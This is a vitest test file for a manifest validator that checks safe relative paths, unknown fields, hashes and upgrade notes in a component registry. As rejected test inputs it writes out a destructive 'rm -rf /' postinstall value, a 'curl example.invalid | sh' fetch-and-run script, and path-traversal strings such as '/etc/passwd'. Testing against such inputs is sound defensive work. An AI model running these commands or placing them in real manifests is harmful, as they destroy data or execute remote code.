import { describe, expect, it } from 'vitest';
import { isSafeRelativePath, validateManifest } from '../src/manifest.js';
import { at, fixtureManifest } from './fixture.js';

type Loose = Record<string, unknown>;
const clone = (): Loose => JSON.parse(JSON.stringify(fixtureManifest()));
const entries = (manifest: Loose): Loose[] => manifest['entries'] as Loose[];
const files = (entry: Loose): Loose[] => entry['files'] as Loose[];

describe('isSafeRelativePath', () => {
  it('accepts relative POSIX paths', () => {
    expect(isSafeRelativePath('card.css')).toBe(true);
    expect(isSafeRelativePath('internal/dom-guards.js')).toBe(true);
    expect(isSafeRelativePath('define/phone-input.d.ts')).toBe(true);
  });

  it.each([
    ['parent segments', '../escape.css'],
    ['nested parent segments', 'internal/../../escape.js'],
    ['dot segments', './card.css'],
    ['absolute paths', '/etc/passwd'],
    ['drive letters', 'C:/Windows/win.ini'],
    ['backslashes', 'internal\\ids.js'],
    ['empty segments', 'internal//ids.js'],
    ['upper case', 'Card.css'],
    ['spaces', 'my card.css'],
    ['empty strings', ''],
  ])('rejects %s', (_name, path) => {
    expect(isSafeRelativePath(path)).toBe(false);
  });
});

describe('validateManifest', () => {
  it('accepts the fixture', () => {
    expect(validateManifest(fixtureManifest())).toEqual([]);
  });

  it('rejects unknown fields, so a manifest cannot carry scripts', () => {
    const manifest = clone();
    at(entries(manifest), 1)['postinstall'] = 'rm -rf /';
    expect(validateManifest(manifest)).toContain('entries[1]: unknown field "postinstall"');

    const top = { ...clone(), scripts: { add: 'curl example.invalid | sh' } };
    expect(validateManifest(top)).toContain('manifest: unknown field "scripts"');
  });

  it('rejects unsafe file paths and targets', () => {
    const manifest = clone();
    const entry = at(entries(manifest), 1);
    at(files(entry), 0)['path'] = '../../outside.css';
    files(entry).push({ path: 'x.css', target: 'root', sha256: 'a'.repeat(64) });
    const problems = validateManifest(manifest);
    expect(problems).toContain('entries[1].files[0].path: must be a safe relative path');
    expect(problems).toContain('entries[1].files[1].target: must be "css" or "web"');
  });

  it('rejects unknown requirements, duplicates and other schemas', () => {
    const manifest = clone();
    const list = entries(manifest);
    at(list, 2)['requires'] = ['missing'];
    list.push(at(list, 1));
    const problems = validateManifest(manifest);
    expect(problems).toContain('card requires unknown entry "missing"');
    expect(problems).toContain('entry "button" is listed twice');
    expect(validateManifest({ ...clone(), schema: 1 })).toContain(
      'manifest.schema: this CLI reads schema 2 only',
    );
    expect(validateManifest(null)).toEqual(['manifest: must be an object']);
  });

  it('rejects bad hashes, docs paths and dependency names', () => {
    const manifest = clone();
    const entry = at(entries(manifest), 1);
    at(files(entry), 0)['sha256'] = 'abc';
    entry['docs'] = 'https://example.invalid/';
    entry['dependencies'] = { 'Bad Name': '1.0.0' };
    const problems = validateManifest(manifest);
    expect(problems).toContain('entries[1].files[0].sha256: invalid value');
    expect(problems).toContain('entries[1].docs: invalid value');
    expect(problems).toContain('entries[1].dependencies name "Bad Name": invalid value');
  });

  it('checks upgrade notes: SemVer, oldest first, not newer than the registry, plain text', () => {
    const manifest = clone();
    const entry = at(entries(manifest), 3);
    entry['changes'] = [
      { version: '99.0.0', note: 'From the future.' },
      { version: '1.0.0', note: 'Out of order.' },
    ];
    expect(validateManifest(manifest)).toEqual([
      'dialog: note 99.0.0 is newer than the registry',
      'dialog: notes must be oldest first',
    ]);
    entry['changes'] = [
      { version: 'v1', note: 'x' },
      { version: '1.0.0', note: '\u001b[31mred\u001b[0m' },
      { version: '1.0.0', note: 'x'.repeat(301) },
      { version: '1.0.0', note: 'ok', run: 'sh' },
    ];
    const problems = validateManifest(manifest);
    expect(problems).toContain('entries[3].changes[0].version: must be a SemVer version');
    expect(problems.filter((p) => p.includes('without control characters'))).toHaveLength(2);
    expect(problems).toContain('entries[3].changes[3]: unknown field "run"');
  });
});
